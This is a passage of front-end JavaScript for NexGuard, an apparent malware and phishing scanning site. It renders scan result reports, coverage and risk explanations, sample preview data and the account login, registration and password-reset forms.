  ready: 'Ready'
};
const STEP_STATUS_LABEL = {
  completed: 'Completed',
  warning_found: 'Warning found',
  unavailable: 'Unavailable',
  timed_out: 'Timed out',
  failed: 'Failed / Inconclusive',
  not_run: 'Not run',
  cached: 'Cached',
  ready: 'Ready'
};
const STEP_STATUS_CLASS = {
  completed: 'step-ok',
  warning_found: 'step-bad',
  unavailable: 'step-muted',
  timed_out: 'step-warn',
  failed: 'step-bad',
  not_run: 'step-muted',
  cached: 'step-ok',
  ready: 'step-ok'
};
const FEEDBACK_LABELS = {
  helpful_report: 'Helpful report',
  false_positive: 'False positive',
  false_negative: 'Missed threat (false negative)',
  unclear_explanation: 'Unclear explanation',
  other: 'Other'
};

function resultView(d) {
  const risk = String(d.risk_level || 'UNDETERMINED').toUpperCase(), high = risk === 'HIGH' || risk === 'CRITICAL', mid = risk === 'MEDIUM';
  const hasIndicators = Array.isArray(d.indicators) && d.indicators.length > 0;
  if (d.status === 'qr_non_url') return { risk: 'UNDETERMINED', tone: 'idle', label: `QR decoded: ${d.qr_info?.content_label || 'Non-URL content'}`, note: d.note || 'This QR code does not contain a website link, so it was not sent to the URL scanner.' };
  if (d.status === 'threat_detected') return { risk, tone: 'bad', label: 'Known threat found in our lists', note: 'Do not open or install this item.' };
  if (d.status === 'warnings_found') return { risk, tone: high ? 'bad' : 'warn', label: 'Warning signs found', note: d.note || 'One or more checks reported suspicious indicators. Review the evidence and coverage; do not treat this item as safe.' };
  if (d.status === 'no_detection') {
    if (hasIndicators) return { risk, tone: high ? 'bad' : 'warn', label: d.partial_result ? 'Warning signs found (partial checks — no threat list match)' : 'Warning signs found (no known malware/feed match)', note: d.note || 'Review the risk indicators below. Absence of a signature/blocklist match does not mean this item is safe.' };
    if (d.partial_result) return { risk, tone: high ? 'bad' : 'warn', label: 'Partial scan: no threat detected in completed checks', note: d.note || 'Some checks were unavailable or did not run. “No threat detected” does not mean this item is safe.' };
    return { risk, tone: high ? 'bad' : mid ? 'warn' : 'ok', label: 'Checks were completed and no threat was found', note: 'Completed checks did not match known threats. This does not guarantee the item is safe.' };
  }
  if (d.status === 'inconclusive') {
    if (hasIndicators && risk !== 'UNDETERMINED') return { risk, tone: high ? 'bad' : 'warn', label: 'Warning signs found (reputation check incomplete)', note: d.note || 'Local heuristics flagged warning signs, while threat feeds did not run. Do not trust this item.' };
    return { risk: 'UNDETERMINED', tone: 'idle', label: 'Could not confirm (Partial / Inconclusive)', note: d.note || 'We could NOT confirm this is safe. Treat it as untrusted.' };
  }
  return { risk, tone: 'idle', label: 'Scan failed', note: d.note || 'The scan did not finish. Please try again later.' };
}

const EXTERNAL_ENGINE_IDS = new Set(['safe_browsing', 'phishtank', 'domain_age']);
function engineScopeLabel(engine) {
  const scope = engine?.scope || (EXTERNAL_ENGINE_IDS.has(engine?.id) ? 'external' : 'local');
  return scope === 'external' ? 'External lookup (opt-in)' : 'Local check';
}
function renderCoverageHTML(coverage) {
  if (!coverage || !Array.isArray(coverage.engines) || !coverage.engines.length) return '';
  return `
    <div class="coverage-panel">
      <div class="coverage-head">
        <strong>Scan coverage</strong>
        <span class="coverage-badge ${coverage.partial ? 'is-partial' : 'is-full'}">${escapeHTML(coverage.summary || '')}</span>
      </div>
      <div class="engine-grid">
        ${coverage.engines.map(e => `
          <div class="engine-card ${STEP_STATUS_CLASS[e.status] || 'step-muted'}">
            <div class="engine-top"><strong>${escapeHTML(e.name)}</strong><span class="engine-pill">${escapeHTML(ENGINE_STATUS_LABEL[e.status] || STEP_STATUS_LABEL[e.status] || e.status)}</span></div>
            <div class="engine-scope">${escapeHTML(engineScopeLabel(e))}</div>
            <p>${escapeHTML(e.detail || '')}</p>
          </div>
        `).join('')}
      </div>
      <p class="coverage-note">Local checks never send your file or link to external services. External lookups run only when you opt in. Unavailable or Not run checks did not execute, and “No detection” is not proof of safety.</p>
    </div>`;
}

function renderPipelineStepsHTML(steps) {
  if (!Array.isArray(steps) || !steps.length) return '';
  return `
    <h3 class="rp-sub">Detection pipeline steps</h3>
    <div class="pipeline-steps">
      ${steps.map((s, idx) => `
        <div class="pipeline-step ${STEP_STATUS_CLASS[s.status] || 'step-muted'}">
          <div class="pipeline-step-head">
            <span class="pipeline-num">${String(idx + 1).padStart(2, '0')}</span>
            <strong>${escapeHTML(s.name)}</strong>
            <span class="engine-pill">${escapeHTML(STEP_STATUS_LABEL[s.status] || s.status)}</span>
          </div>
          <p>${escapeHTML(s.summary || '')}</p>
        </div>
      `).join('')}
    </div>`;
}

function renderWhyBreakdownHTML(why, fallbackInd) {
  const findings = Array.isArray(why?.findings) && why.findings.length ? why.findings : fallbackInd;
  if (!findings.length) return '<p class="muted-copy">No individual risk findings were reported.</p>';
  return `
    <div class="why-breakdown">
      ${findings.map(f => {
    const sev = f.severity === 'high' ? 'high' : f.severity === 'medium' ? 'medium' : 'low';
    const contrib = Number.isFinite(f.score_contribution) ? f.contribution_note || `+${f.score_contribution} points` : '';
    return `
          <article class="why-card severity-${sev}">
            <div class="why-top">
              <span class="severity-dot" aria-hidden="true"></span>
              <strong>${escapeHTML(f.title)}</strong>
              ${f.confidence ? `<span class="why-chip">Confidence: ${escapeHTML(f.confidence)}</span>` : ''}
              ${contrib ? `<span class="why-chip why-score">${escapeHTML(contrib)}</span>` : ''}
            </div>
            <p>${escapeHTML(f.evidence || '')}</p>
            ${f.source ? `<div class="why-meta">Source: <strong>${escapeHTML(f.source)}</strong></div>` : ''}
          </article>`;
  }).join('')}
    </div>`;
}

function renderQrPreviewHTML(qrInfo) {
  if (!qrInfo) return '';
  return `
    <div class="qr-preview-box">
      <div class="qr-preview-head">
        <strong>Extracted QR content</strong>
        <span class="type-pill">${escapeHTML(qrInfo.content_label || qrInfo.content_type || 'QR')}</span>
      </div>
      <div class="hash-value">
        <code>${escapeHTML(qrInfo.safe_display || qrInfo.decoded_content || '')}</code>
        <button class="btn btn-secondary btn-small" type="button" data-copy-qr>Copy</button>
      </div>
      <p class="fine-print">Displayed as plain text. NexGuard never visits or opens QR links automatically.</p>
    </div>`;
}

function renderExternalLookupStatusHTML(ext) {
  if (!ext || typeof ext !== 'object') return '';
  const cfg = ext.configured || {};
  const configuredList = [
    cfg.circl_hashlookup ? 'CIRCL hashlookup' : '',
    cfg.malwarebazaar ? 'MalwareBazaar' : '',
    cfg.safe_browsing ? 'Google Safe Browsing' : '',
    cfg.phishtank ? 'PhishTank' : '',
    cfg.rdap ? 'RDAP (domain age)' : ''
  ].filter(Boolean);
  const ranList = Array.isArray(ext.ran) ? ext.ran : [];
  const cachedList = Array.isArray(ext.cached) ? ext.cached : [];
  return `
    <div class="safe-callout" style="margin:12px 0">
      <strong>External lookup status: ${ext.consented ? 'Consent granted' : 'Consent off (local checks only)'}</strong>
      <p>${escapeHTML(ext.summary || '')}</p>
      ${ext.data_sent === 'sha256_only' ? '<p class="fine-print">Data sent: SHA-256 fingerprint only; no file bytes were sent. Hashes can still identify known files.</p>' : ''}
      <p class="fine-print" style="margin-top:4px">Configured for this target: ${escapeHTML(configuredList.length ? configuredList.join(', ') : 'None')} · Ran this scan: ${escapeHTML(ranList.length ? ranList.join(', ') : 'None')} · Cached results: ${escapeHTML(cachedList.length ? cachedList.join(', ') : 'None')}</p>
    </div>`;
}

function renderResult(kind, d) {
  const el = $(RESULT_EL[kind] || RESULT_EL.FILE), v = resultView(d);
  const missingSource = d.status === 'inconclusive' ? (d.note || (kind === 'URL' ? 'Missing: threat list and Google Safe Browsing API key.' : 'No malware detection check completed.')) : '';
  const score = Number.isFinite(d.risk_score) ? Math.max(0, Math.min(100, Math.round(d.risk_score))) : null;
  const ind = (d.indicators || []).map(i => ({ severity: String(i.severity || '').toLowerCase(), title: i.title || 'Finding', evidence: i.evidence || i.explanation || '', source: i.source || '' }));
  const riskClass = riskClassForLevel(v.risk);
  const nextActions = Array.isArray(d.next_actions) && d.next_actions.length
    ? d.next_actions
    : [{ ok: 'Open files only from sources you trust, and keep your antivirus on.', warn: 'Do not open it yet. Ask the sender, or scan with another trusted tool.', bad: 'Do not open, install or click it. Delete it, and tell the sender if you know them.', idle: 'Try again later. Until then, treat the item as untrusted.' }[v.tone]];
  const summary = `${v.label} - Risk ${v.risk}${score !== null ? ` (${score}/100)` : ''}\nItem: ${d.target_name || 'n/a'}\nSHA-256: ${d.sha256 || 'n/a'}\nScan ID: ${d.scan_id || 'n/a'}\nDiagnostics ID: ${d.diagnostics_id || 'n/a'}`;
  const isPartial = Boolean(d.partial_result || d.status === 'inconclusive' || d.status === 'scan_error');

  el.hidden = false; el.dataset.tone = v.tone;
  el.classList.remove('risk-low', 'risk-medium', 'risk-high', 'risk-critical', 'risk-undetermined');
  el.classList.add(`risk-${riskClass}`);
  el.innerHTML = `
    ${d.status === 'threat_detected' ? '<div class="threat-banner">Known threat found in our lists</div>' : ''}
    ${isPartial && d.status !== 'threat_detected' && d.status !== 'qr_non_url' ? `<div class="partial-banner"><strong>Partial scan result:</strong> ${escapeHTML(d.coverage?.summary || 'Not all checks completed')}. “No threat detected” does not mean “safe.”</div>` : ''}
    ${d.already_scanned ? `<div class="repeat-banner"><strong>Already checked before.</strong> This exact item was first checked on ${escapeHTML(new Date(d.scanned_at).toLocaleString())} and has been submitted ${Number(d.times_submitted) || 2} times. We are showing that result and did not scan it again. <span class="seen-chip">Seen before · ${Number(d.times_submitted) || 2} submissions</span></div>` : ''}
    ${renderQrPreviewHTML(d.qr_info)}
    <div class="rp-head">
      <div class="rp-ring" role="img" aria-label="Risk score ${score ?? 'not available'}"><svg viewBox="0 0 120 120"><circle class="rp-track" cx="60" cy="60" r="52"/><circle class="rp-value" cx="60" cy="60" r="52" style="--off:${(326.7 * (1 - (score ?? 0) / 100)).toFixed(1)}"/></svg><div><b>${score ?? '—'}</b><small>RISK</small></div></div>
      <div class="rp-label"><span class="rp-pill risk-${riskClass}${riskClass === 'critical' ? ' risk-pulse' : ''}">${escapeHTML(v.risk)}</span><h2>${escapeHTML(v.label)}</h2><p>${escapeHTML(v.note)}</p>${missingSource && !d.partial_result ? `<p class="missing-source">${escapeHTML(missingSource)}</p>` : ''}</div>
    </div>
    <div class="rp-meta"><div><span>Item</span><strong>${escapeHTML(d.target_name || '—')}</strong></div><div><span>Type</span><strong>${escapeHTML(d.target_type || kind)}</strong></div><div><span>Checked</span><strong>${escapeHTML(d.scanned_at ? new Date(d.scanned_at).toLocaleString() : '—')}</strong></div><div><span>Scan ID</span><strong>${escapeHTML(d.scan_id || '—')}</strong></div></div>
    ${d.sha256 ? `<div class="rp-hash"><span>SHA-256</span><div class="hash-value"><code>${escapeHTML(d.sha256)}</code><button class="btn btn-secondary btn-small" type="button" data-copy-hash>Copy</button></div></div>` : ''}
    ${d.apk_info ? `<div class="apk-metadata"><h3 class="rp-sub">APK package metadata</h3><div class="rp-meta"><div><span>App name</span><strong>${escapeHTML(d.apk_info.app_name || 'Unknown')}</strong></div><div><span>Package</span><strong>${escapeHTML(d.apk_info.package_name || 'Unknown')}</strong></div><div><span>Version</span><strong>${escapeHTML(d.apk_info.version_name || 'Unknown')} (${escapeHTML(d.apk_info.version_code || 'Unknown')})</strong></div><div><span>SDK / Permissions</span><strong>Min ${escapeHTML(d.apk_info.min_sdk || '?')} · Target ${escapeHTML(d.apk_info.target_sdk || '?')} · ${Number(d.apk_info.requested_permissions) || 0} perms</strong></div><div><span>Exported components</span><strong>${d.apk_info.manifest_parsed === false ? 'Manifest unreadable' : `${Number(d.apk_info.exported_total) || 0} total (${Number(d.apk_info.exported_activities) || 0} act · ${Number(d.apk_info.exported_services) || 0} svc · ${Number(d.apk_info.exported_receivers) || 0} rcv · ${Number(d.apk_info.exported_providers) || 0} prv)`}</strong></div><div><span>Build flags</span><strong>${d.apk_info.manifest_parsed === false ? 'Manifest unreadable' : (d.apk_info.debuggable ? 'Debuggable (android:debuggable=true)' : 'Debuggable flag off')}</strong></div></div>${d.apk_info.cert_sha256 ? `<div class="rp-hash" style="margin-top:8px"><span>Cert SHA-256</span><div class="hash-value"><code>${escapeHTML(d.apk_info.cert_sha256)}</code></div></div>` : ''}<p class="fine-print">Package metadata, exported components, permissions, and certificate fingerprints are static signals self-reported by the APK. They do not prove maliciousness or publisher authenticity.</p></div>` : ''}
    ${renderCoverageHTML(d.coverage)}
    ${renderExternalLookupStatusHTML(d.external_lookups)}
    ${renderPipelineStepsHTML(d.pipeline_steps)}
    <h3 class="rp-sub">Why this result?</h3>
    ${renderWhyBreakdownHTML(d.why_breakdown, ind)}
    <div class="rp-next"><strong>What to do next</strong><ul class="next-action-list">${nextActions.map(a => `<li>${escapeHTML(a)}</li>`).join('')}</ul></div>
    <details class="rp-diagnostics">
      <summary>Developer diagnostics</summary>
      <div class="diag-grid">
        <div><span>Diagnostics ID</span><code>${escapeHTML(d.diagnostics_id || '—')}</code></div>
        <div><span>Reason code</span><code>${escapeHTML(d.inconclusive_reason || 'NONE')}</code></div>
        <div><span>Scan ID</span><code>${escapeHTML(d.scan_id || '—')}</code></div>
      </div>
    </details>
    <div class="inline-feedback">
      <div class="inline-feedback-head"><strong>Was this report helpful?</strong><span>Feedback does not alter verdicts automatically. <a class="text-link" href="#privacy" data-route="privacy">Privacy notice</a></span></div>
      <div class="inline-feedback-controls">
        <select class="text-input" data-fb-category aria-label="Feedback category">
          <option value="helpful_report">Helpful report</option>
          <option value="false_positive">False positive (flagged safe item)</option>
          <option value="false_negative">Missed threat (false negative)</option>
          <option value="unclear_explanation">Unclear explanation</option>
          <option value="other">Other</option>
        </select>
        <input class="text-input" type="text" data-fb-comment maxlength="300" aria-label="Optional feedback note" aria-describedby="feedbackNotePrivacy" placeholder="Optional note…">
        <button class="btn btn-secondary btn-small" type="button" data-fb-submit>Send feedback</button>
      </div>
      <p class="fine-print" id="feedbackNotePrivacy">Do not include OTPs, passwords, PINs, CVVs, card details, or private URLs. Notes stay in the configured NexGuard backend, are not shown in public summaries, and are deleted after the configured retention period (90 days by default).</p>
      <p class="form-success" data-fb-status role="status" hidden></p>
      <p class="form-error" data-fb-error role="alert" hidden></p>
    </div>
    <div class="rp-actions"><button class="btn btn-secondary btn-small" type="button" data-copy>Copy report</button><button class="btn btn-secondary btn-small" type="button" data-download-json>Download JSON</button><button class="btn btn-secondary btn-small" type="button" data-prepare-report>Prepare scam report</button></div>
    <p class="fine-print">No scan can prove that something is 100% safe. Results show only what our checks could find.</p>`;
  $('[data-copy]', el).addEventListener('click', () => copyText(summary, 'Report copied.'));
  $('[data-download-json]', el)?.addEventListener('click', () => downloadReportJson(kind, d));
  $('[data-prepare-report]', el)?.addEventListener('click', () => prepareComplaintFromScan(kind, d));
  $('[data-copy-hash]', el)?.addEventListener('click', () => copyText(d.sha256, 'Hash copied'));
  $('[data-copy-qr]', el)?.addEventListener('click', () => copyText(d.qr_info?.safe_display || d.qr_info?.decoded_content || '', 'QR content copied'));
  $('[data-fb-submit]', el)?.addEventListener('click', async btnEv => {
    const btn = btnEv.currentTarget;
    const statusEl = $('[data-fb-status]', el);
    const errEl = $('[data-fb-error]', el);
    if (statusEl) { statusEl.textContent = ''; statusEl.hidden = true; }
    if (errEl) { errEl.textContent = ''; errEl.hidden = true; }
    if (!capabilities.feedback) {
      if (errEl) { errEl.textContent = 'Feedback submission is disabled in static demo mode.'; errEl.hidden = false; }
      return;
    }
    const category = $('[data-fb-category]', el).value;
    const comment = $('[data-fb-comment]', el).value.trim();
    btn.disabled = true; btn.textContent = 'Sending…';
    try {
      const fbRes = await apiRequest('/api/feedback', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ scan_id: d.scan_id || null, target_type: d.target_type || kind, category, comment })
      });
      if (statusEl) {
        statusEl.textContent = fbRes?.message || 'Thank you. Your feedback was recorded for quality review.';
        statusEl.hidden = false;
      }
      toast('Feedback recorded for quality review.');
      $('[data-fb-comment]', el).value = '';
      btn.textContent = 'Sent ✓';
    } catch (err) {
      const msg = friendlyError(err);
      if (errEl) { errEl.textContent = msg; errEl.hidden = false; }
      toast(msg);
      btn.disabled = false; btn.textContent = 'Send feedback';
    }
  });
  el.scrollIntoView({ behavior: reduceMotion() ? 'auto' : 'smooth', block: 'nearest' });
}
async function copyText(value, successMessage) {
  try {
    if (navigator.clipboard?.writeText) await navigator.clipboard.writeText(value);
    else { const box = document.createElement('textarea'); box.value = value; box.style.position = 'fixed'; box.style.opacity = '0'; document.body.appendChild(box); box.select(); if (!document.execCommand('copy')) throw new Error(); box.remove(); }
    toast(successMessage);
  } catch { toast('Could not copy.'); }
}
function downloadReportJson(kind, data) {
  try {
    const cleanId = String(data?.scan_id || kind || 'report').replace(/[^a-zA-Z0-9_-]/g, '').slice(0, 40) || 'report';
    const blob = new Blob([JSON.stringify(data, null, 2)], { type: 'application/json' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `nexguard-${cleanId}.json`;
    document.body.appendChild(a);
    a.click();
    a.remove();
    setTimeout(() => URL.revokeObjectURL(url), 1000);
    toast('JSON report downloaded.');
  } catch { toast('Could not download JSON report.'); }
}
function renderResultError(kind, message, errObj = null) {
  const el = $(RESULT_EL[kind] || RESULT_EL.FILE);
  const actions = errObj?.next_actions?.length ? errObj.next_actions : (errObj?.next_action ? [errObj.next_action] : []);
  const codes = Array.isArray(errObj?.codes) && errObj.codes.length ? errObj.codes : null;
  const canRetry = errObj?.error_code !== 'BINARY_UPLOADS_DISABLED' && capabilities.apiConfigured;
  el.classList.remove('risk-low', 'risk-medium', 'risk-high', 'risk-critical', 'risk-undetermined');
  el.classList.add('risk-undetermined');
  el.hidden = false; el.dataset.tone = 'idle';
  el.innerHTML = `<div class="rp-error"><div class="rp-icon">!</div><div>
    <h2>Something went wrong</h2>
    <p>${escapeHTML(message || 'We could not complete the scan. Please try again later.')}</p>
    ${actions.length ? `<ul class="next-action-list">${actions.map(a => `<li>${escapeHTML(a)}</li>`).join('')}</ul>` : ''}
    ${codes ? `<p class="fine-print">Detected ${codes.length} QR codes. Crop to a single code before scanning.</p>` : ''}
    ${(errObj?.error_code || errObj?.diagnostics_id) ? `<details class="rp-diagnostics"><summary>Developer diagnostics</summary><div class="diag-grid"><div><span>Error code</span><code>${escapeHTML(errObj.error_code || 'UNKNOWN')}</code></div><div><span>Diagnostics ID</span><code>${escapeHTML(errObj.diagnostics_id || '—')}</code></div></div></details>` : ''}
    ${canRetry ? '<button class="btn btn-secondary btn-small" type="button" data-retry>Try again</button>' : ''}
  </div></div>`;
  $('[data-retry]', el)?.addEventListener('click', () => window.dispatchEvent(new CustomEvent('nexguard:retry', { detail: { kind } })));
}
window.NexGuard = { showResult: renderResult, showError: renderResultError };

/* Design preview: open the site with ?preview in the address to see sample results. Sample data, not a real scan. */
if (new URLSearchParams(location.search).has('preview')) {
  const base = { target_name: 'sample_report.pdf', target_type: 'FILE', scan_id: 'DEMO-0001', diagnostics_id: 'NGD-PREVIEW', scanned_at: new Date().toISOString(), sha256: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08' };
  const sampleCov = (yaraStatus = 'completed') => ({
    completed: [yaraStatus, 'completed'].filter(s => s === 'completed' || s === 'warning_found').length,
    total: 2,
    partial: yaraStatus !== 'completed' && yaraStatus !== 'warning_found',
    summary: `${[yaraStatus, 'completed'].filter(s => s === 'completed' || s === 'warning_found').length} of 2 checks completed`,
    engines: [
      { id: 'file_structure', name: 'File Structure, Archive & Macro Checks', status: 'completed', detail: 'Sample structure check.' },
      { id: 'yara', name: 'YARA Pattern Rules', status: yaraStatus, detail: 'Sample YARA status; rule-based checks are limited and do not prove safety.' }
    ]
  });
  const SAMPLES = {
    'No threats': { ...base, status: 'no_detection', risk_level: 'LOW', risk_score: 10, indicators: [], coverage: sampleCov() },
    'Suspicious': { ...base, status: 'warnings_found', partial_result: true, risk_level: 'MEDIUM', risk_score: 55, coverage: sampleCov('warning_found'), indicators: [{ severity: 'medium', title: 'File contains macros', evidence: 'Hidden commands may run if you enable content.' }, { severity: 'medium', title: 'Suspicious text pattern', evidence: 'Rule matched: Suspicious_PowerShell_Words' }] },
    'Threat': { ...base, status: 'threat_detected', risk_level: 'CRITICAL', risk_score: 90, coverage: sampleCov('warning_found'), indicators: [{ severity: 'high', title: 'Hash matches a listed malware sample', evidence: 'Example MalwareBazaar hash match (sample data)' }, { severity: 'high', title: 'File type does not match its name', evidence: 'Name says .pdf, contents look like EXE' }] },
    'Could not scan': { ...base, status: 'inconclusive', partial_result: true, inconclusive_reason: 'ENGINE_UNAVAILABLE', risk_level: 'UNDETERMINED', risk_score: null, coverage: sampleCov('unavailable'), indicators: [] },
    'Error': null
  };
  const bar = document.createElement('div'); bar.className = 'preview-bar';
  bar.innerHTML = '<span>DESIGN PREVIEW · sample data, not a real scan</span>' + Object.keys(SAMPLES).map(k => `<button type="button">${escapeHTML(k)}</button>`).join('');
  document.body.appendChild(bar);
  bar.addEventListener('click', e => {
    const k = e.target.closest('button')?.textContent; if (!k) return;
    const kind = { url: 'URL', apk: 'APK', qr: 'QR' }[state.route] || 'FILE';
    if (!['file', 'url', 'apk', 'qr'].includes(state.route)) navigate('file');
    setTimeout(() => SAMPLES[k] ? renderResult(kind, { ...SAMPLES[k], target_type: kind }) : renderResultError(kind), 450);
  });
}

function setAccountMode(mode, { preserveNotice = false } = {}) {
  state.accountMode = mode;
  const registering = mode === 'register';
  $('#loginTab').classList.toggle('active', !registering);
  $('#registerTab').classList.toggle('active', registering);
  $('#loginTab').setAttribute('aria-selected', String(!registering));
  $('#registerTab').setAttribute('aria-selected', String(registering));
  $('#confirmPasswordWrap').hidden = !registering;
  $('#accountUsernameWrap').hidden = !registering;
  $('#accountUsername').required = registering;
  $('#accountEmail').name = registering ? 'email' : 'identifier';
  $('#accountEmail').type = registering ? 'email' : 'text';
  $('#accountEmail').autocomplete = registering ? 'email' : 'username';
  $('#accountEmail').placeholder = registering ? 'you@example.com' : 'you@example.com or username';
  $('#accountIdentifierLabel').textContent = registering ? 'Email address' : 'Email or username';
  $('#forgotPasswordLink').hidden = registering;
  $('#passwordResetFlow').hidden = true;
  $('#registrationVerifyFlow').hidden = true;
  $('#accountForm').hidden = false;
  state.pendingRegistrationEmail = '';
  $('#accountConfirmPassword').required = registering;
  $('#accountPassword').autocomplete = registering ? 'new-password' : 'current-password';
  $('#accountSubmitButton').innerHTML = `${registering ? 'Create account' : 'Login'} <span>→</span>`;
  $('#accountError').hidden = true;
  if (!preserveNotice && $('#accountNotice')) { $('#accountNotice').textContent = ''; $('#accountNotice').hidden = true; }
}
function setFormError(id, message) {
  const el = $(id); if (!el) return;
  el.textContent = message || ''; el.hidden = !message;
}
function setFormNotice(id, message) {
  const el = $(id); if (!el) return;
  el.textContent = message || ''; el.hidden = !message;
}
function validEmail(value) { return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(value); }
function togglePasswordVisibility(inputId, buttonId) {
  const input = $(`#${inputId}`), button = $(`#${buttonId}`);
  const show = input.type === 'password';
  input.type = show ? 'text' : 'password';
  button.classList.toggle('is-visible', show);
  button.setAttribute('aria-label', show ? 'Hide password' : 'Show password');
  button.title = show ? 'Hide password' : 'Show password';
}
$('#passwordToggle').addEventListener('click', () => togglePasswordVisibility('accountPassword', 'passwordToggle'));
$('#confirmPasswordToggle').addEventListener('click', () => togglePasswordVisibility('accountConfirmPassword', 'confirmPasswordToggle'));
$('#resetNewPasswordToggle').addEventListener('click', () => togglePasswordVisibility('resetNewPassword', 'resetNewPasswordToggle'));
$('#resetConfirmPasswordToggle').addEventListener('click', () => togglePasswordVisibility('resetConfirmPassword', 'resetConfirmPasswordToggle'));
$('#loginTab').addEventListener('click', () => setAccountMode('login'));
$('#registerTab').addEventListener('click', () => setAccountMode('register'));
[$('#loginTab'), $('#registerTab')].forEach((tab, idx, list) => {
  tab?.addEventListener('keydown', event => {
    if (['ArrowLeft', 'ArrowRight', 'Home', 'End'].includes(event.key)) {
      event.preventDefault();
      const target = event.key === 'Home' ? list[0] : event.key === 'End' ? list[1] : list[(idx + 1) % list.length];
      setAccountMode(target.id === 'registerTab' ? 'register' : 'login');
      target.focus();
    }
  });
});
$('#backToLoginButton')?.addEventListener('click', () => {
  $('#passwordResetFlow').hidden = true;
  $('#accountForm').hidden = false;
  setAccountMode('login');
  $('#accountEmail').focus();
});

function showPasswordResetStep(step) {
  $$('[data-reset-step]').forEach(form => { form.hidden = Number(form.dataset.resetStep) !== step; });
  $('#resetPasswordEmailLabel').textContent = $('#resetEmail').value.trim();
}
$('#forgotPasswordLink').addEventListener('click', () => {
  const identifier = $('#accountEmail').value.trim();
  $('#resetEmail').value = validEmail(identifier) ? identifier : '';
  $('#accountForm').hidden = true;
  $('#passwordResetFlow').hidden = false;
  setFormNotice('#accountNotice', '');
  setFormError('#accountError', '');
  $('#resetRequestNotice').hidden = true;
  $('#resetContinueToOtpButton').hidden = true;
  showPasswordResetStep(1);
  $('#resetEmail').focus();
});
$('#resetOtp').addEventListener('input', event => { event.currentTarget.value = event.currentTarget.value.replace(/\D/g, '').slice(0, 6); });
$('#registrationOtp').addEventListener('input', event => { event.currentTarget.value = event.currentTarget.value.replace(/\D/g, '').slice(0, 6); });
$('#deleteAccountOtp').addEventListener('input', event => { event.currentTarget.value = event.currentTarget.value.replace(/\D/g, '').slice(0, 6); });
$('#resetRequestForm').addEventListener('submit', async event => {
  event.preventDefault();
  const email = $('#resetEmail').value.trim(), button = $('#resetRequestButton');
  setFormError('#resetRequestError', '');
  if (!validEmail(email)) { setFormError('#resetRequestError', 'Enter a valid email address.'); return; }
  button.disabled = true; button.textContent = 'Sending…';
  try {
    const data = await apiRequest('/api/forgot-password', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email }) });
    $('#resetRequestNotice').textContent = data.message || 'A reset code was sent to your registered email address.';
    $('#resetRequestNotice').hidden = false;
    $('#resetOtp').value = data.dev_otp || '';
    $('#resetContinueToOtpButton').hidden = false;
  } catch (err) { setFormError('#resetRequestError', friendlyError(err)); }
  finally { button.disabled = false; button.textContent = 'Request reset code'; }
});
$('#resetContinueToOtpButton').addEventListener('click', () => {
  showPasswordResetStep(2);
  $('#resetOtp').focus();
});
$('#resetVerifyForm').addEventListener('submit', async event => {
  event.preventDefault();
  const email = $('#resetEmail').value.trim(), otp = $('#resetOtp').value.trim(), button = $('#resetVerifyButton');
  setFormError('#resetVerifyError', '');
  if (!/^\d{6}$/.test(otp)) { setFormError('#resetVerifyError', 'Enter the 6-digit code.'); return; }
  button.disabled = true; button.textContent = 'Verifying…';
  try {
    await apiRequest('/api/verify-reset-code', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email, otp }) });
    showPasswordResetStep(3);
    $('#resetNewPassword').focus();
  } catch (err) { setFormError('#resetVerifyError', friendlyError(err)); }
  finally { button.disabled = false; button.textContent = 'Verify code'; }
});
$('#resetPasswordForm').addEventListener('submit', async event => {
  event.preventDefault();
  const email = $('#resetEmail').value.trim(), otp = $('#resetOtp').value.trim();
  const password = $('#resetNewPassword').value, confirm = $('#resetConfirmPassword').value, button = $('#resetSubmitButton');
  setFormError('#resetPasswordError', '');
  if (password.length < 8) { setFormError('#resetPasswordError', 'Password must be at least 8 characters.'); return; }
  if (password !== confirm) { setFormError('#resetPasswordError', 'Passwords do not match.'); return; }
  button.disabled = true; button.textContent = 'Updating…';
  try {
    await apiRequest('/api/reset-password', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email, otp, new_password: password }) });
    $('#passwordResetFlow').hidden = true;
    $('#accountForm').hidden = false;
    setAccountMode('login', { preserveNotice: true });
    $('#accountEmail').value = email;
    $('#accountPassword').value = '';
    $('#accountConfirmPassword').value = '';
    $('#resetOtp').value = '';
    $('#resetNewPassword').value = '';
    $('#resetConfirmPassword').value = '';
    setFormNotice('#accountNotice', 'Password updated. Please log in with your new password.');
    toast('Password updated, please log in');
  } catch (err) { setFormError('#resetPasswordError', friendlyError(err)); }
  finally { button.disabled = false; button.textContent = 'Reset password'; }
});
$('#accountForm').addEventListener('submit', async event => {
  event.preventDefault();
  setFormNotice('#accountNotice', '');
  if (!capabilities.accounts) {
    setFormError('#accountError', 'Accounts are disabled in this static demo without a persistent backend.');
    return;
  }
  const identifier = $('#accountEmail').value.trim(), email = identifier, password = $('#accountPassword').value;
  const username = $('#accountUsername').value.trim();
  const registering = state.accountMode === 'register', button = $('#accountSubmitButton');
  if (registering) {
    state.pendingRegistrationEmail = '';
  }
  setFormError('#accountError', '');
  if (registering && !validEmail(email)) { setFormError('#accountError', 'Enter a valid email address.'); return; }
  if (!registering && !identifier) { setFormError('#accountError', 'Enter your email address or username.'); return; }
  if (registering && !/^[A-Za-z][A-Za-z0-9_]{2,31}$/.test(username)) { setFormError('#accountError', 'Username must be 3–32 characters, start with a letter, and use only letters, numbers, or underscores.'); return; }
  if (registering && ['admin','support','root','nexguard','system','help','api','null','undefined'].includes(username.toLowerCase())) { setFormError('#accountError', 'That username is reserved. Choose another one.'); return; }
  if (password.length < 8) { setFormError('#accountError', 'Password must be at least 8 characters.'); return; }
  if (registering && $('#accountConfirmPassword').value !== password) { setFormError('#accountError', 'Passwords do not match.'); return; }
  button.disabled = true;
  button.textContent = registering ? 'Creating account…' : 'Logging in…';
  try {
    if (registering) {
      const result = await apiRequest('/api/register', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username, email, password }) });
      if (result.code_sent !== true) { setFormError('#accountError', 'The server did not confirm delivery of a verification code. Please try again.'); return; }
      state.pendingRegistrationEmail = email;
      $('#registrationEmailLabel').textContent = email;
